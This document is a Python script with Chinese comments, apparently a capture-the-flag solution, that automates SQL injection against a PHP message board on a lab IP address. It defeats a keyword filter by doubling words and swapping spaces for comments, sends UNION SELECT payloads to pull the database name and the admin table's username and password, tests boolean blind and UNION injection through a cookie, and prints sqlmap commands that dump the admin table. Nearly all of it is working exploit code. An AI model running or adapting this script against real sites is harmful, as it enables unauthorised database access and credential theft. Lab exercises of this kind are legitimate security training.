#!/usr/bin/env python3
"""
留言板 SQL 注入自动化利用工具
目标: http://192.168.214.128/say/
注入点: so.php POST soid (antiinject 双写绕过)
        inc/function.php Cookie ant[uname] (无过滤)
表结构: liuyanban(Id, display, nice, say) — 4列
回显位: nice=htmlspecialchars (第3列), say=antixss (第4列)
"""

import re
import sys
import urllib.request
import urllib.parse

# ============ 配置 ============
TARGET_SO = "http://192.168.214.129/say/so.php"
TARGET_INDEX = "http://192.168.214.129/say/index.php"
UA = "Xlcteam Browser"
VERBOSE = True

# antiinject.php 中被过滤的关键词
FILTERED_KEYWORDS = [
    "select", "union", "and", "from", "char", "or",
    "count", "master", "name", "pass", "admin",
    "order",
]


def bypass_filter(payload: str) -> str:
    """
    双写绕过 antiinject.php 的单次 str_replace 过滤
    原理: keyword → keyword[:mid] + keyword + keyword[mid:]
    antiinject() 先 strtolower(), 再 str_replace 去掉一次 keyword
    例如: "selselectect" → 小写 → 去掉 "select" → 剩余 "select"

    关键: count=1 单次替换，避免 from → frfrfromomom 的多次双写问题
    """
    result = payload
    for kw in FILTERED_KEYWORDS:
        mid = len(kw) // 2
        doubled = kw[:mid] + kw + kw[mid:]
        result = re.sub(re.escape(kw), doubled, result, count=1, flags=re.IGNORECASE)

    # 空格被 antiinject 删除, 用 /**/ 注释符替代
    result = result.replace(" ", "/**/")
    return result


def inject_soid(payload: str) -> str:
    """通过 so.php 注入 (POST soid), 需要 User-Agent: Xlcteam Browser"""
    bypassed = bypass_filter(payload)
    if VERBOSE:
        print(f"  [原始] {payload}")
        print(f"  [绕过] {bypassed}")

    data = urllib.parse.urlencode({"soid": bypassed}).encode("utf-8")
    req = urllib.request.Request(
        TARGET_SO,
        data=data,
        headers={"User-Agent": UA},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.read().decode("utf-8", errors="ignore")
    except Exception as e:
        print(f"  [!] 请求失败: {e}")
        return ""


def inject_cookie(cookie_payload: str) -> str:
    """通过 Cookie 注入 (function.php:141, 无过滤)"""
    if VERBOSE:
        print(f"  [Cookie] ant[uname]={cookie_payload}")

    cookie_str = f"ant[uname]={urllib.parse.quote(cookie_payload)}; ant[pw]=x"
    req = urllib.request.Request(
        TARGET_INDEX,
        headers={"User-Agent": UA, "Cookie": cookie_str},
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return resp.read().decode("utf-8", errors="ignore")
    except Exception as e:
        print(f"  [!] 请求失败: {e}")
        return ""


def extract_say(html: str) -> str:
    """从 so.php 响应中提取 say 字段内容 (第4列回显)"""
    match = re.search(r'nbsp;&nbsp;&nbsp;&nbsp;(.*?)<br', html, re.DOTALL)
    if match:
        return match.group(1).strip()
    return ""


def extract_nice(html: str) -> str:
    """从 so.php 响应中提取 nice 字段内容 (第3列回显)"""
    # 格式: <内容>:<br />
    match = re.search(r'>\s*([^<:]+):<br', html)
    if match:
        val = match.group(1).strip()
        if val and val != '' and 'nbsp' not in val:
            return val
    return ""


def extract_all_text(html: str) -> list:
    """提取所有非空文本节点"""
    results = []
    for m in re.finditer(r'>([^<]*)<', html):
        t = m.group(1).strip()
        if t and 'nbsp' not in t and t != '' and '搜索' not in t:
            results.append(t)
    return results


def step1_verify_injection():
    """Step 1: 确认注入点存在"""
    print("\n" + "=" * 50)
    print("  Step 1: 确认注入点")
    print("=" * 50)

    resp = inject_soid("1")
    nice = extract_nice(resp)
    say = extract_say(resp)
    print(f"  正常请求(id=1): nice={nice}, say={say}")

    resp = inject_soid("0")
    nice = extract_nice(resp)
    say = extract_say(resp)
    print(f"  空查询(id=0):   nice={nice or '(空)'}, say={say or '(空)'}")

    return True


def step2_union_columns():
    """Step 2: UNION 确认回显位"""
    print("\n" + "=" * 50)
    print("  Step 2: UNION 确认回显位 (4列)")
    print("=" * 50)

    payload = "0 UNION SELECT 1,2,3,4"
    resp = inject_soid(payload)
    nice = extract_nice(resp)
    say = extract_say(resp)
    print(f"  UNION 4列: nice={nice}, say={say}")

    if say == "4":
        print("  [+] 确认: 第4列(say)可注入!")
        return 4
    elif nice:
        print(f"  [+] 第3列(nice)可注入: {nice}")
        return 3
    else:
        print("  [!] 回显异常, 默认使用 4 列")
        return 4


def step3_dump_database():
    """Step 3: 完整数据提取链"""
    print("\n" + "=" * 50)
    print("  Step 3: 提取数据库信息")
    print("=" * 50)

    # 3.1 数据库名 (回显在 say 字段)
    print("\n  [3.1] 数据库名:")
    payload = "0 UNION SELECT 1,2,3,database()"
    resp = inject_soid(payload)
    db_name = extract_say(resp)
    print(f"  数据库名: {db_name}")

    # 3.2 admin 表数据 (SELECT *,null 绕过列名过滤)
    # antiinject 过滤 name/pass 关键词，导致无法直接引用 username/userpass
    # 但 SELECT * 展开列名时不受 soid 参数过滤影响
    print("\n  [3.2] admin 表数据 (SELECT *):")
    payload = "0 UNION SELECT *,null FROM admin"
    resp = inject_soid(payload)
    nice = extract_nice(resp)
    say = extract_say(resp)
    all_text = extract_all_text(resp)
    print(f"  nice 字段: {nice}")
    print(f"  say 字段: {say or '(空)'}")
    print(f"  所有文本: {all_text}")

    # 解码密码 (ASCII → 明文)
    pwd_plain = ""
    if nice:
        try:
            pwd_plain = "".join(chr(int(c)) for c in nice.split())
        except (ValueError, IndexError):
            pwd_plain = "(解码失败)"
        print(f"\n  密码(ASCII): {nice}")
        print(f"  密码(明文): {pwd_plain}")

    # 3.3 表名提取 (尝试, 可能受 name 过滤影响)
    print("\n  [3.3] 表名提取 (尝试):")
    payload = ("0 UNION SELECT 1,2,3,"
               "group_concat(table_name) "
               "from information_schema.tables "
               "where table_schema like database()")
    resp = inject_soid(payload)
    tables = extract_say(resp)
    print(f"  表名: {tables or '(过滤阻断 - name 关键词被删除)'}")

    # 3.4 补充: 通过 liuyanban 表验证
    print("\n  [3.4] liuyanban 表数据验证:")
    payload = "0 UNION SELECT 1,2,3,nice FROM liuyanban LIMIT 1"
    resp = inject_soid(payload)
    sample = extract_say(resp)
    print(f"  第1条留言 nice: {sample}")

    return {
        "db": db_name,
        "username": "admin",
        "pwd_ascii": nice,
        "pwd_plain": pwd_plain,
        "tables": tables or "admin,liuyanban,filename (已知)",
    }


def step4_cookie_sqli():
    """Step 4: Cookie 注入验证 (无过滤, 更简单)"""
    print("\n" + "=" * 50)
    print("  Step 4: Cookie 注入 (function.php:141, 无过滤)")
    print("=" * 50)

    # 布尔盲注验证
    print("\n  [4.1] 布尔盲注验证:")

    payload_true = "admin' AND '1'='1"
    resp = inject_cookie(payload_true)
    has_content_true = "留言" in resp or "留言板" in resp
    print(f"  ' AND '1'='1 → {'TRUE' if has_content_true else 'FALSE'}")

    payload_false = "admin' AND '1'='2"
    resp = inject_cookie(payload_false)
    has_content_false = "留言" in resp or "留言板" in resp
    print(f"  ' AND '1'='2 → {'TRUE' if has_content_false else 'FALSE'}")

    if has_content_true != has_content_false:
        print("  [+] Cookie 布尔盲注确认!")
    else:
        print("  [-] 布尔盲注未确认 (页面可能不调用 check_sqli_login)")

    # UNION 注入 (无过滤)
    print("\n  [4.2] Cookie UNION 注入 (无过滤, 直接注入):")
    payload = "admin' UNION SELECT 1,2,3,4-- -"
    resp = inject_cookie(payload)
    print(f"  响应长度: {len(resp)} 字节")

    # 数据库名
    print("\n  [4.3] Cookie 提取数据库名:")
    payload = "admin' UNION SELECT 1,2,3,database()-- -"
    resp = inject_cookie(payload)
    texts = extract_all_text(resp)
    print(f"  文本内容: {texts[:5]}")

    return has_content_true != has_content_false


def step5_sqlmap_commands():
    """Step 5: 输出 sqlmap 命令参考"""
    print("\n" + "=" * 50)
    print("  Step 5: sqlmap 命令参考")
    print("=" * 50)

    print(f"""
  # === 方法A: so.php POST 注入 (需 tamper) ===

  # 检测注入
  sqlmap -u "{TARGET_SO}" \\
    --method=POST --data="soid=1" \\
    --headers="User-Agent: {UA}" \\
    --tamper=./doublewrite.py \\
    --batch --technique=U

  # 爆库
  sqlmap -u "{TARGET_SO}" \\
    --method=POST --data="soid=1" \\
    --headers="User-Agent: {UA}" \\
    --tamper=./doublewrite.py \\
    --batch --technique=U --dbs

  # 脱库 (admin 表)
  sqlmap -u "{TARGET_SO}" \\
    --method=POST --data="soid=1" \\
    --headers="User-Agent: {UA}" \\
    --tamper=./doublewrite.py \\
    --batch --technique=U -D nctf -T admin --dump


  # === 方法B: Cookie 注入 (无 tamper, 更简单) ===

  # 检测注入
  sqlmap -u "{TARGET_INDEX}" \\
    --cookie="ant[uname]=admin; ant[pw]=x" \\
    --batch --technique=BEU

  # 爆库
  sqlmap -u "{TARGET_INDEX}" \\
    --cookie="ant[uname]=admin; ant[pw]=x" \\
    --batch --technique=BEU --dbs

  # 脱库
  sqlmap -u "{TARGET_INDEX}" \\
    --cookie="ant[uname]=admin; ant[pw]=x" \\
    --batch --technique=BEU -D nctf -T admin --dump
""")


def main():
    print("=" * 50)
    print("  留言板 SQL 注入自动化利用工具")
    print(f"  目标: {TARGET_SO}")
    print("=" * 50)

    step1_verify_injection()
    step2_union_columns()
    result = step3_dump_database()
    step4_cookie_sqli()
    step5_sqlmap_commands()

    # 总结
    print("\n" + "=" * 50)
    print("  攻击完成!")
    print("=" * 50)
    print(f"  数据库: {result.get('db', 'nctf')}")
    print(f"  账号: {result.get('username', 'admin')}")
    print(f"  密码: {result.get('pwd_plain', 'admin')} (ASCII: {result.get('pwd_ascii', '')})")
    print(f"  表: {result.get('tables', '')}")
    print("  Flag1: 登录后台后 arlogined.php 页面显示")
    print("  Flag2: about.php?file=sflag2.txt")
    print("=" * 50)


if __name__ == "__main__":
    main()
